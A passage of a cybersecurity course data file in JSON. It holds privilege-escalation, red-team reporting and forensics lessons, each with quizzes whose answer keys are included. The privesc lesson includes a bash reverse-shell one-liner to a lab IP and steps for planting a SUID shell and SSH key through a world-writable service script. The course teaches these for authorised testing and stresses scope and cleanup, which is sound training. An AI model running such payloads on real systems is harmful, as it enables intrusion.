                "3": "SELinux denials are immediate and land in the audit log; a precise, repeatable 60-second timeout is a session or proxy limit, and the fix (different port or channel) follows from that."
              }
            },
            {
              "q": "The tomcat:s3cret credential that opened the manager console also unlocks the company's Jenkins server two subnets away. Which l2 web application lesson does this validate, and what does it change about your next move?",
              "o": [
                "It validates that Tomcat and Jenkins share a password hashing algorithm; compare the stored hashes directly",
                "It validates credential reuse across management interfaces; the l2 lesson that one weak credential tends to be systemic; test the same password against other in-scope admin surfaces and report the pattern, not just the instance",
                "It means Jenkins is automatically exploitable; mark it compromised in the report",
                "Nothing; different services isolate their authentication stores, so one credential proves nothing"
              ],
              "a": 1,
              "why": "Credential reuse is a systemic finding: report the pattern and test in-scope siblings, since fix-once-reuse-everywhere is the highest-value remediation the client can make.",
              "d": {
                "0": "Password storage and algorithms differ per service; you cannot compare Tomcat's config plaintext to Jenkins hashes; what you can do is reuse the plaintext itself, which is the actual finding.",
                "2": "A working credential is evidence of exposure, not demonstrated compromise; the report distinguishes proven access from assumed impact; marking Jenkins compromised without testing is exactly the overstatement the critique lesson warns about.",
                "3": "Services isolate their stores but administrators reuse passwords; the empirical pattern is so common it is a named finding class; store isolation never stopped a human from retyping the same password."
              }
            }
          ]
        },
        {
          "id": "privesc",
          "title": "Privilege escalation & post-exploitation",
          "mins": 13,
          "puzzle": {
            "q": "Your sudo -l output on the target shows exactly one grant: (root) NOPASSWD: /usr/bin/systemctl restart app.service. A teammate sighs: 'restarting a service is not privilege escalation, that is its job.' Look at the artifact's service file and permissions; what did the teammate forget to read?",
            "hint": "The grant names the restart; the unit file names what gets executed; and by whom.",
            "answer": "systemctl restart runs as root, and root executes whatever ExecStart points to. The unit points at /usr/local/bin/app.sh, which is world-writable (rwxrwxrwx); so the tomcat account edits the script, triggers the restart, and root executes the edited file. The grant is narrow; the file it executes is not. Narrow grants on writable targets are one of the most reliable escalation patterns in the l1 Linux lesson."
          },
          "analogy": {
            "model": "A sudo grant is a valet key: it starts the car but only for a short trip at low speed; except here the valet also gets to swap the engine before every trip, because the engine bay was left unlocked.",
            "breaks": "Real valet keys are tamper-proof hardware; sudo grants are one line in a config file whose target's permissions were last set by whoever owned the file. The model also hides timing: the valet drives when called, while your edited script executes the instant anyone; a cron job, a monitoring restart; triggers the service, so your payload can run frequently and accidentally."
          },
          "practice": {
            "worked": "The artifact chain, narrated: sudo -l shows the restart grant; that is the trigger. cat the unit: ExecStart=/usr/local/bin/app.sh, User=appuser; the service runs as appuser, but the restart action executes the script in the privileged context, which is the distinction that matters. ls -la: rwxrwxrwx root root; tomcat is neither owner nor group, but the world-write bit covers it. Plan: back up app.sh, replace it with a payload that copies a root-owned SUID shell, run sudo systemctl restart app.service, verify with id, restore the original script. Every step is reversible; that is what makes it clean.",
            "step2": "Nearly finished: your payload writes to root's authorized_keys and adds a SUID bash copy. One judgment remains: the unit says User=appuser; so which part of the restart actually runs as root, and how do you verify your payload executed with root privileges?",
            "step2sol": "The restart action itself; root invoking systemctl, which executes the ExecStart command; runs with root privileges; the User= line governs the long-running service process that ExecStart launches, not the privileged execution context of the restart. Verify empirically: have the payload write id output to /tmp/pwn.txt; if it shows uid=0, the script executed as root.",
            "step3": "Half done: the SUID payload worked and you hold a root shell. Finish professionally: list the four cleanup-and-evidence steps that make this escalation reportable and reversible.",
            "step3sol": "One: capture evidence first; screenshots of sudo -l, the modified script, the root id output; before changing anything back. Two: restore the original app.sh byte-for-byte and verify its hash against the backup. Three: remove artifacts; the SUID copy, temp files, the added SSH key. Four: record the exact commands in the report so the client can reproduce the finding and retest after remediation.",
            "blank": "Blank slate: on a fresh target you find sudo -l grants (root) NOPASSWD: /usr/bin/zip. Write the complete escalation note: the GTFOBins technique, the exact command sequence, why the technique works in terms of how zip executes its features, and the cleanup steps that leave the host unchanged."
          },
          "critique": {
            "brief": "A teammate's escalation write-up proposes this against the artifact. It works; but one detail will burn them on a production engagement.",
            "code": "Finding: world-writable app.sh + sudo restart grant.\nExploit: overwrite app.sh entirely with:\n  #!/bin/bash\n  bash -i >& /dev/tcp/10.10.14.2/4445 0>&1\nThen: sudo systemctl restart app.service.\nRoot shell obtained. Done.",
            "fix": "Replacing the script with a reverse-shell one-liner destroys the service: the original ExecStart is gone, the application breaks on the next restart, and the client's monitoring pages; on production, that is an availability incident you caused. Correct: back up the original, append the payload or have it copy out a SUID shell, trigger the restart, then restore the original and re-verify the service runs. The broken assumption: proof of root is worth breaking the thing you were hired not to break."
          },
          "intro": "<p><strong>Privilege escalation</strong> moves you from a low-privilege foothold (like a web server account) to full system control (<code>root</code> or <code>SYSTEM</code>). Most real-world escalations come from misconfigurations, not kernel zero-days: loose <code>sudo</code> rules, root-owned SUID binaries, writable cron jobs, or leaked credentials.</p>",
          "artifact": {
            "caption": "sudo -l, service definition and permissions on target",
            "type": "terminal",
            "body": "$ sudo -l\nUser tomcat may run the following commands:\n<span class=\"err\">    (root) NOPASSWD: /usr/bin/systemctl restart app.service</span>\n$ cat /etc/systemd/system/app.service\n[Service]\nExecStart=/usr/local/bin/app.sh\nUser=appuser\n$ ls -la /usr/local/bin/app.sh\n<span class=\"err\">-rwxrwxrwx 1 root root 412 app.sh</span>\n<span class=\"cm\"># root restarts a script the tomcat user can overwrite</span>",
            "notes": "<p><span class=\"an\">Read</span>tomcat may restart a service whose ExecStart script is world-writable: overwrite app.sh with a root payload, trigger the restart, done. No kernel exploit required; this is the config-misconfiguration class, not a memory bug.</p>"
          },
          "diagram": {
            "title": "Escalation decision path",
            "svg": "<svg viewBox=\"0 0 720 170\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"45\" width=\"110\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"75\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">service shell</text><line x1=\"130\" y1=\"67\" x2=\"155\" y2=\"67\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"160,67 150,62 150,72\" fill=\"hsl(217 32% 30%)\"/><rect x=\"160\" y=\"45\" width=\"110\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"215\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">sudo -l</text><line x1=\"270\" y1=\"67\" x2=\"295\" y2=\"67\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"300,67 290,62 290,72\" fill=\"hsl(217 32% 30%)\"/><rect x=\"300\" y=\"45\" width=\"110\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"355\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">SUID / cron</text><line x1=\"410\" y1=\"67\" x2=\"435\" y2=\"67\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"440,67 430,62 430,72\" fill=\"hsl(217 32% 30%)\"/><rect x=\"440\" y=\"45\" width=\"110\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"495\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">writable svc</text><line x1=\"550\" y1=\"67\" x2=\"575\" y2=\"67\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"580,67 570,62 570,72\" fill=\"hsl(217 32% 30%)\"/><rect x=\"580\" y=\"45\" width=\"110\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"635\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">root</text></svg>"
          },
          "explain": "<div class=\"explain\"><h4>The Linux privilege escalation checklist</h4><ol><li><strong><code>sudo -l</code></strong>: check what commands you can run as root. Bare binaries like <code>find</code>, <code>vim</code>, <code>rsync</code>, or <code>python3</code> have documented shell-escape tricks (GTFOBins).</li><li><strong>SUID binaries</strong>: files owned by root with the <code>s</code> bit run as root for any caller.</li><li><strong>Scheduled jobs &amp; services</strong>: look for root-run cron jobs or systemd services executing scripts that a low-privilege user can edit.</li><li><strong>Credentials on disk</strong>: check <code>.env</code> files, shell history, SSH keys, and config files with loose permissions.</li></ol><h4>Common traps</h4><ul><li>Jumping straight to noisy kernel exploits risks crashing the server and tipping off defenders when a simple <code>sudo -l</code> misconfiguration is sitting right there.</li></ul></div>",
          "simple": {
            "title": "Shell to root",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">service shell</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">sudo -l</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">root</text></svg>"
          },
          "recall": "Check misconfigurations before kernel exploits: sudo -l (GTFOBins), root SUID binaries, writable cron/service scripts, and leaked local credentials.",
          "quiz": [
            {
              "q": "Given the sudo -l output and the service file in the artifact, what is the cleanest escalation?",
              "o": [
                "Write a malicious unit file into /etc/systemd/system and daemon-reload",
                "Overwrite the world-writable /usr/local/bin/app.sh with a root payload, then run sudo systemctl restart app.service",
                "Brute-force the root password over SSH as tomcat",
                "Restart the service in a rapid loop to win a race condition"
              ],
              "a": 1,
              "why": "The grant is limited to restarting an existing service, but that service executes a script tomcat controls; overwrite plus restart is deterministic root.",
              "d": {
                "0": "Writing into /etc/systemd/system requires root; exactly what you lack; the grant covers restarting an existing unit, not authoring new ones. Work with the file you can already write.",
                "2": "Brute-forcing root SSH as tomcat ignores that you already hold local code execution; network brute force is slower, noisier and pointless when a deterministic local path exists.",
                "3": "There is no race to win: the service executes the script at every restart, on demand, as root; deterministic paths need no timing luck; racing is for conditions that are only momentarily true."
              }
            },
            {
              "q": "GTFOBins lists /usr/bin/vim with the SUID bit set on the target. What does that buy you?",
              "o": [
                "Encrypted file access as the vim service user",
                "A root shell; vim can spawn :!sh with the inherited effective UID",
                "Kernel-level code execution through the terminal driver",
                "Nothing; SUID on editors is stripped by every hardened baseline"
              ],
              "a": 1,
              "why": "SUID vim runs with effective root, and its shell escape inherits it; GTFOBins exists precisely to map binaries to these techniques.",
              "d": {
                "0": "There is no vim service user; SUID executes with the file owner's identity, root here; the escalation is the inherited effective UID, which the correct option states.",
                "2": "The terminal driver grants no kernel execution; SUID vim is userspace: the editor's own shell-escape feature spawns a process with the editor's effective privileges.",
                "3": "Hardened baselines do strip SUID from most binaries; but the question states the bit is set on this target, so the baseline question is already answered by observation."
              }
            },
            {
              "q": "During privesc enumeration you find database credentials in Tomcat's context.xml. Why test them against su and SSH on the same box?",
              "o": [
                "Tomcat hashes passwords with the same algorithm as /etc/shadow",
                "Credential reuse is common; the same password often unlocks another account or service on the host",
                "JDBC drivers publish the root password over the network",
                "context.xml files always contain the root password by convention"
              ],
              "a": 1,
              "why": "Reused passwords across service accounts are a standing pattern; testing found secrets against local accounts costs seconds and frequently pays root.",
              "d": {
                "0": "Tomcat's context.xml stores plaintext or lightly-obscured passwords in Java properties format; nothing like the SHA-512 hashes in /etc/shadow; the reuse test is empirical, not algorithmic.",
                "2": "JDBC drivers transport credentials to the database; they publish nothing; the reuse hypothesis comes from administrator behavior, not protocol design.",
                "3": "Convention is doing a lot of work there; context.xml usually holds the application's database user, sometimes privileged, never reliably root; test what you find, do not assume which account it opens."
              }
            },
            {
              "q": "The artifact's ls -la shows -rwxrwxrwx 1 root root for app.sh. From the l1 Linux permissions lesson, which single character in that string is the actual escalation enabler for the tomcat account; and why is the owner column irrelevant to that conclusion?",
              "o": [
                "The setuid bit; it makes the script run as root automatically on execution",
                "The final w of rwxrwxrwx; the other-class write bit lets any account, including tomcat, modify a root-owned file; ownership determines which class's bits apply, and the other bits apply to everyone",
                "The x bits; execute permission implicitly grants read access to the file contents",
                "The root root ownership; being owned by root is what makes the file privileged"
              ],
              "a": 1,
              "why": "The other-class write bit is the whole story: tomcat matches the other class, so its w applies regardless of root ownership; that is how a root-owned file becomes editable by a service account.",
              "d": {
                "0": "rwxrwxrwx shows no s anywhere; setuid displays as s in the user triplet (rws), and scripts do not honor setuid the way binaries do. Read the actual string before naming a bit.",
                "2": "Execute permission controls running the file, not reading it; read is the r bit; a file can be executable without being readable, a distinction the l1 lesson treats explicitly.",
                "3": "Root ownership is context, not access; it tells you whose bits those are; tomcat gains nothing from ownership and everything from the world-writable bit."
              }
            }
          ]
        },
        {
          "id": "redteam",
          "title": "Red team vs penetration test & reporting",
          "mins": 12,
          "puzzle": {
            "q": "The purple-team debrief: your red team chain ran Tuesday through Thursday. The SOC's SIEM logged every single step; all 14 alerts fired. Yet the incident was declared only on Friday, after a user's phone call. Fourteen detections, zero response. Where does the engagement say the failure actually lives?",
            "hint": "A detection that fires and changes nothing; which part of the detection lifecycle never executed?",
            "answer": "The failure lives in response, not detection: alerting without triage, ownership or playbooks is logging, not defense. This is exactly what a red team is hired to measure; the distinction between testing prevention (a pen test) and testing detection and response (a red team). The deliverable is not 14 more alerts; it is the analysis of why 14 firings produced no action; alert fatigue, missing ownership, missing playbook."
          },
          "analogy": {
            "model": "A red team is a fire drill with a hired arsonist: the alarms all sound on schedule, and what you are actually testing is whether anyone grabs an extinguisher, who calls the brigade, and how long the roll call takes.",
            "breaks": "Fire drills have one building and a known alarm tone; adversary emulation is noisy, multi-day and indistinguishable from a real incident until attributed. And unlike fires, the attacker adapts to the drill; the next campaign avoids whatever this one taught you to watch; so the drill must exercise process, not signatures."
          },
          "practice": {
            "worked": "Writing the finding from the debrief, each sentence made measurable: observation; 14 SIEM alerts fired across the chain's techniques during the three-day window. Analysis; alert-to-response latency was 72 hours with no triage record; alerts routed to a queue with no named owner. Impact; the chain completed three of five objectives undetected-in-practice. Remediation; assign queue ownership, define escalation SLAs, map each of the 14 alerts to a playbook step. Every clause is countable; the metric, not the adjective, is the finding.",
            "step2": "Nearly finished: the client pushes back; 'our dashboard shows 80 percent ATT&CK coverage'. One judgment left: why does dashboard coverage not contradict your finding, and what single number would you propose they track instead?",
            "step2sol": "Coverage maps techniques to the existence of detections, not to their operation; a rule can exist, be disabled, be tuned into noise, or alert into an unowned queue. Propose alert-to-action latency (or MTTD and MTTR from their own incident history): it measures the response loop the dashboard never touches.",
            "step3": "Half done: the technical findings are written. Finish the deliverable: draft the three-sentence executive summary that answers 'were we ready?' without a single acronym.",
            "step3sol": "Sentence one: an adversary emulating a realistic intrusion operated inside your environment for three days. Sentence two: every technical alarm fired correctly, and no one acted on any of them until a member of staff phoned it in. Sentence three: the investment that closes this gap is a response process; ownership, escalation and practice; rather than more detection rules. Plain words, each already backed by evidence.",
            "blank": "Blank slate: design the one-page red team engagement summary for a client whose detection worked but response did not; list the sections, what goes in each, and the three metrics you would print on the front page with their measured values."
          },
          "critique": {
            "brief": "A red team's final slide makes this claim about the engagement. One phrase quietly misuses the report's own evidence.",
            "code": "ENGAGEMENT OUTCOME\n- 14/14 attack steps generated SIEM alerts\n- 0 alerts triaged within SLA\n- Conclusion: our detections are world-class;\n  the SOC team needs retraining.",
            "fix": "The evidence shows the detection layer fired, but world-class is unearned: 14 rules nobody acts on are not functioning detections; detection includes the operational loop. And retraining does not follow: unowned queues, missing playbooks and SLA gaps are management controls, not analyst skill gaps. Correct conclusion: detection exists but is not operationalized; remediation spans process and ownership. The broken assumption: firing equals detecting."
          },
          "intro": "<p>A <strong>penetration test</strong> finds as many vulnerabilities as possible within a defined scope and hands over a prioritized fix list. A <strong>red team</strong> emulates a real adversary over weeks to test whether your SOC can actually detect and stop an intrusion. <strong>Purple teaming</strong> puts offense and defense in the same room to close detection gaps fast.</p>",
          "artifact": {
            "caption": "report finding: exposed Tomcat manager",
            "type": "policy",
            "body": "FINDING  L3-04 · Tomcat manager exposed with weak credentials\nSeverity: High   Asset: 10.10.20.15:8081\n<span class=\"kw\">Evidence</span>: manager accepted tomcat:s3cret; WAR deploy returned OK (log 12, shot 4).\n<span class=\"kw\">Impact</span>: remote code execution as the tomcat service account.\n<span class=\"kw\">Remediation</span>: bind manager to localhost, rotate credentials, enforce\n           role-based access, deploy applications via CI/CD only.\n<span class=\"cm\"># every claim traceable to a command output, log or screenshot</span>",
            "notes": "<p><span class=\"an\">Read</span>One finding = one fixable problem, tied to evidence and remediation. 'Harden Tomcat' is not a finding; 'manager reachable from 0.0.0.0 with tomcat:s3cret' is; it names the asset, the proof and the fix.</p>"
          },
          "explain": "<div class=\"explain\"><h4>Pen test vs. red team vs. purple team</h4><ul><li><strong>Penetration test</strong>: short, focused, broad coverage. Goal = find and document vulnerabilities so engineering can patch them.</li><li><strong>Red team</strong>: stealthy, objective-driven (for example, 'reach the payroll database'). Goal = test the SOC's detection, alerting, and response under realistic conditions.</li><li><strong>Purple team</strong>: collaborative exercise where red runs a technique, blue checks whether the SIEM/EDR saw it, and both tune the detection together on the spot.</li></ul><h4>Writing reports that get fixed</h4><p>A useful finding pairs a clear business impact (what an attacker can steal or break) with exact reproduction steps and a concrete fix. If the SOC never saw a 3-day red-team chain, the #1 finding is the telemetry/detection blind spot, not just the initial bug.</p></div>",
          "simple": {
            "title": "Scope to report",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"145\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">scope + RoE</text><rect x=\"280\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"365\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">attack chain</text><rect x=\"500\" y=\"45\" width=\"170\" height=\"44\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"585\" y=\"72\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">findings</text></svg>"
          },
          "recall": "Pen test = find and fix vulnerabilities. Red team = test SOC detection and response. Purple team = collaborate live to close detection gaps.",
          "quiz": [
            {
              "q": "The client asks why the red team engagement cost more than last year's pen test yet produced fewer findings. Best answer?",
              "o": [
                "The team underperformed relative to last year's effort",
                "Red team measures detection and response over time; fewer, deeper attack chains are the expected output, not a finding count",
                "Red team findings are classified and cannot be counted",
                "A pen test with more findings is always better value for money"
              ],
              "a": 1,
              "why": "The deliverables differ: depth of emulation and measured defensive response replace finding volume as the success metric.",
              "d": {
                "0": "Underperformance is an assumption the deliverable contradicts; fewer, deeper chains with measured defensive response is the designed output of adversary emulation; judge against the engagement's objectives, not last year's count.",
                "2": "Classification theater does not survive a client debrief; findings are counted and briefed; the real answer is that the success metric differs, which the correct option states.",
                "3": "Finding count as a value metric is the pen test mindset this lesson exists to correct; volume is easy to inflate and measures nothing about detection or response quality."
              }
            },
            {
              "q": "Your draft finding reads: 'Several services were misconfigured and should be hardened.' A senior reviewer's most likely criticism?",
              "o": [
                "The sentence is too short for an executive summary",
                "It names no asset, no evidence and no specific fix; a finding must be verifiable and actionable",
                "Findings should state only CVSS scores, not prose",
                "It belongs in the methodology section, not the findings"
              ],
              "a": 1,
              "why": "Every finding needs asset, evidence and remediation; aggregate vagueness is the most common first-draft failure.",
              "d": {
                "0": "Length is irrelevant; executive summaries must be short; the criticism is that there is nothing verifiable in the sentence, not that it is brief.",
                "2": "CVSS scores vulnerabilities, not findings about configuration or process; and a score without asset, evidence and fix is still not actionable.",
                "3": "Methodology describes how you worked; this sentence attempts to be a finding; moving it does not fix that it names no asset and no remediation."
              }
            },
            {
              "q": "Mid-engagement you find credentials for a sister company's VPN on a domain share. Scope says megacorp.example only. What now?",
              "o": [
                "Use them; attack chains routinely cross legal entities",
                "Document them as a finding and stop; out-of-scope access requires written approval under the rules of engagement",
                "Ask the helpdesk to reset the accounts for you",
                "Test one login to confirm they are valid, then stop"
              ],
              "a": 1,
              "why": "Scope is contractual. Even a single login is unauthorized access; the finding itself is valuable evidence of cross-entity credential exposure.",
              "d": {
                "0": "Routinely is exactly wrong; cross-entity access without written approval is unauthorized regardless of how common attack chains make it; scope is contractual, not traditional.",
                "2": "Having a helpdesk reset accounts you found credentials for is social engineering against your own client's process; out of scope and unauthorized.",
                "3": "One test login is still a login against a system the scope excludes; validation does not make it authorized; document and stop."
              }
            },
            {
              "q": "During the engagement the SIEM's beaconing correlation rule fires on your C2; and is auto-closed as benign by a tuning exception added last quarter. Reusing the l2 security operations lesson on detection tuning, what is the correct red team finding about that exception?",
              "o": [
                "The tuning exception was a mistake; all exceptions reduce security and should be removed",
                "The exception is a documented, deliberate trade-off; the finding is that it was never re-validated: tuning exceptions need review dates and measured false-positive baselines, or they silently become permanent blind spots",
                "SIEM correlation rules cannot be tuned without vendor support",
                "The red team should have avoided triggering tuned rules, to keep the test fair"
              ],
              "a": 1,
              "why": "Tuning is legitimate engineering; the failure is governance; an exception without an expiry or review became a permanent gap, and the red team just measured its cost.",
              "d": {
                "0": "Blanket-removing exceptions recreates the alert fatigue that caused the tuning; the l2 lesson is that tuning is engineering, and the finding targets the exception's governance, not its existence.",
                "2": "Correlation rules are customer configuration in every major SIEM; the vendor-boundary claim dodges the actual finding about exception lifecycle and review.",
                "3": "Avoiding tuned rules would make the test dishonest; the engagement exists to measure monitoring as it actually operates, exceptions included."
              }
            }
          ]
        }
      ],
      "challenge": [
        {
          "q": "nmap -sV shows 8081/tcp open http Apache Tomcat 9.0.58 and http-enum finds /manager/html. What is your next enumeration step?",
          "o": [
            "Scan for SMB shares on 445",
            "Attempt manager authentication with common or leaked credentials, then check deploy permissions",
            "Run a UDP scan of the top 100 ports",
            "Fingerprint the OS with -O and pause for the report"
          ],
          "a": 1,
          "why": "An exposed manager console invites a credential test followed by a deploy check; the shortest verified path to code execution.",
          "d": {
            "0": "Scanning for SMB inventories a different protocol; the artifact already names the exact management surface on 8081; enumerating elsewhere ignores the shortest verified path sitting in your own output.",
            "2": "A UDP top-100 sweep adds latency and rarely touches an HTTP management console; the finding in hand (manager exposure) defines the next step, not protocol coverage ambitions.",
            "3": "OS fingerprinting pauses active progress for metadata; the manager console invites a credential test now; OS version changes nothing about that decision."
          }
        },
        {
          "q": "You hold a shell as tomcat. sudo -l grants NOPASSWD systemctl restart on a unit whose ExecStart script is world-writable. Fastest root path?",
          "o": [
            "Kernel exploit for the running kernel version",
            "Append a root shell command to the script and trigger the restart via sudo",
            "Brute-force root SSH with a wordlist",
            "Compile a SUID binary in /tmp and execute it"
          ],
          "a": 1,
          "why": "The grant lets root execute a file you control; editing the script and restarting is deterministic, while the other paths are slow or unprivileged.",
          "d": {
            "0": "Kernel exploits are the last resort, not the first; slow, crash-prone and blind to the deterministic path the sudo grant plus writable script already offers.",
            "2": "Brute-forcing root SSH requires network reachability to sshd, wordlist luck and time; while a local, root-executed file edit is deterministic; always prefer the grant you already hold.",
            "3": "Compiling a SUID binary in /tmp yields tomcat-level privileges, not root; SUID bits are set by root on files root owns; your own binary executes as you."
          }
        },
        {
          "q": "Your scope excludes production. A pivoted scan accidentally reaches a production database host. Correct action?",
          "o": [
            "Continue; scope limits are advisory, not blocking",
            "Stop, document the accidental access in the report, and notify the client contact per the rules of engagement",
            "Delete the logs showing the access to avoid noise",
            "Pivot further to demonstrate full impact"
          ],
          "a": 1,
          "why": "Rules of engagement govern scope breaches: halt, disclose, document. Silent continuation or log tampering destroys trust and possibly the contract.",
          "d": {
            "0": "Scope limits are contractual, not advisory; continuing after a known breach converts an accident into willful unauthorized access, the finding that ends engagements.",
            "2": "Deleting logs to hide your own access is evidence tampering; it destroys the client's ability to verify what happened and is grounds for contract termination regardless of intent.",
            "3": "Pivoting further multiplies the breach; each additional out-of-scope host deepens the violation; the professional move is to stop and document the one that already happened."
          }
        },
        {
          "q": "OSINT finds an expired certificate for staging-old.megacorp.example; current DNS has no record. Why record it anyway?",
          "o": [
            "Expired certificates are always critical findings by themselves",
            "Forgotten assets frequently resurface with weak patching and no monitoring; historical DNS may reveal a live address",
            "The certificate authority will notify the client automatically",
            "It proves the client's IT team is non-compliant"
          ],
          "a": 1,
          "why": "Stale inventory entries mark unmanaged attack surface; historical DNS and CT logs establish whether the asset still lives before active testing.",
          "d": {
            "0": "Expired certificates are routine hygiene findings, not critical ones; the reason to record this asset is its neglect profile, not its certificate date.",
            "2": "Certificate authorities notify the certificate subscriber, not the browsing public; no CA email reaches your client about an asset IT has forgotten.",
            "3": "Non-compliance framing is an auditor's conclusion, not a recon observation; the actionable fact is that an unmonitored, possibly-live asset exists outside the client's inventory."
          }
        },
        {
          "q": "Which line belongs in a finding's Evidence field?",
          "o": [
            "The server appeared misconfigured during testing",
            "nmap -sV 10.10.20.15: 8081/tcp open Tomcat 9.0.58; manager login tomcat:s3cret accepted (log 12, screenshot 4)",
            "Industry best practice recommends hardening Tomcat deployments",
            "The development team confirmed the issue on a call"
          ],
          "a": 1,
          "why": "Evidence must be a reproducible observation with its source; opinion and hearsay belong nowhere in the findings section.",
          "d": {
            "0": "The server appeared misconfigured is an impression, not evidence; no command output, no reproducible observation, nothing a reviewer can re-run.",
            "2": "Best-practice citations belong in remediation context, never in the evidence field; they support the fix, they do not prove the finding on this asset.",
            "3": "A verbal confirmation is hearsay; valuable as a lead, inadmissible as evidence; find the log line or screenshot that shows the issue."
          }
        }
      ]
    },
    {
      "id": "forensics",
      "title": "Digital Forensics & Incident Evidence",
      "code": "DFIR",
      "skill": "Acquire disk, memory and network evidence with a defensible chain of custody and build an incident timeline from Windows artifacts, Volatility output and Zeek logs.",
      "blurb": "Chain of custody, Windows artifacts, Volatility, log correlation and timelines.",
      "tags": "volatility mft prefetch usnjrnl registry zeek chain of custody timeline acquisition",
      "subs": [
        {
          "id": "process",
          "title": "Evidence, acquisition & chain of custody",
          "mins": 10,
          "puzzle": {
            "q": "Your acquisition log records sha256 e3b0c442... for dc01-mem.raw. A reviewing attorney asks: how do I know the file on your analysis workstation today is that file? You re-run the hash and it matches. The attorney asks the follow-up that matters: what does a matching hash prove; and, just as important, what does it not prove?",
            "hint": "Integrity is one property. Ask when the hash was first recorded, and by whom.",
            "answer": "A matching hash proves the analyzed copy is bit-identical to the file that existed when the acquisition hash was recorded; continuity from that moment forward. It does not prove what happened at the moment of acquisition: the hash was computed by your tooling on your hardware, so authenticity of the original capture rests on the surrounding log, the witness line and the tool's reliability; which is exactly why the chain-of-custody record exists alongside the hash."
          },
          "analogy": {
            "model": "A hash is a wax seal on an envelope: press it once at sealing, and anyone can later confirm the letter inside was not swapped since; the seal either still matches the sender's ring or it does not.",
            "breaks": "A seal can be forged by whoever holds the ring; a hash recorded by the same person who handled the evidence only binds the timeline they attest to. And unlike wax, a hash says nothing about what the letter means; a matching hash confirms identity of bytes, not honesty of the process that produced them."
          },
          "practice": {
            "worked": "Reading the acquisition log as evidence, line by line: 08:41:02 RAM captured; establishes volatile state existed and was taken first, per the order of volatility. 08:41:05 hash recorded; three seconds later, so hashing was part of the acquisition procedure, not an afterthought. 08:44:30 POWERED OFF; the boundary: everything volatile after this moment is gone by design, not by neglect. analyst and witness named; two people can attest to the event. The log is written for the hostile question, not the friendly one.",
            "step2": "Nearly finished: the witness was in the room but did not watch the hash being computed. One judgment remains: does the chain-of-custody entry survive that fact, and what single practice would have made the witness's attestation stronger?",
            "step2sol": "Yes; the witness attests the capture event, not every keystroke; the log's granularity carries the rest. Stronger practice: have the witness countersign the hash line itself, or record the hash on the evidence form the witness signs, so one signature covers both the event and the value.",
            "step3": "Half done: you now image the disk. Finish the log design: specify the complete set of fields every acquisition entry in this case needs, so the next responder extends the record without gaps.",
            "step3sol": "Timestamp in UTC, action, asset, artifact name, hash algorithm and value, tool and version, analyst, witness, form or case reference, and storage location. The design rule: every field answers a question a defense expert would ask; who, what, when, where, how verified. An entry missing any field is the gap cross-examination probes.",
            "blank": "Blank slate: draft the one-page acquisition procedure card for your IR team's first-on-scene responder: the order-of-volatility steps, the exact log fields, and the three mistakes that most commonly break custody; each with its prevention."
          },
          "critique": {
            "brief": "A responder's evidence-handling notes contain one step that quietly weakens the strongest artifact they have.",
            "code": "Acquired dc01-mem.raw (hashed, logged).\nAnalyzed a working copy on the IR workstation.\nFindings written.\nCleanup: deleted the original dc01-mem.raw\nand its hash record to free USB space.\nThe working copy remains.",
            "fix": "Deleting the original orphans the working copy: the hash in the custody log now describes a file that no longer exists, and the copy's integrity rests on nothing but your word; the matched pair of original and recorded hash is what makes the hash meaningful. Correct: retain the original or a verified archive copy with its hash, recorded in the log with its storage location. The broken assumption: once analyzed, the hash has done its job; it does its job continuously, every time the evidence is re-examined."
          },
          "intro": "<p><strong>Digital forensics</strong> preserves evidence so it holds up in an investigation or courtroom. You collect data in the <strong>order of volatility</strong> (RAM and live network state before disk), hash every image immediately, work only on copies, and record every handoff in a <strong>chain of custody</strong> log.</p>",
          "artifact": {
            "caption": "acquisition log: dc01 incident IR-2026-118",
            "type": "log",
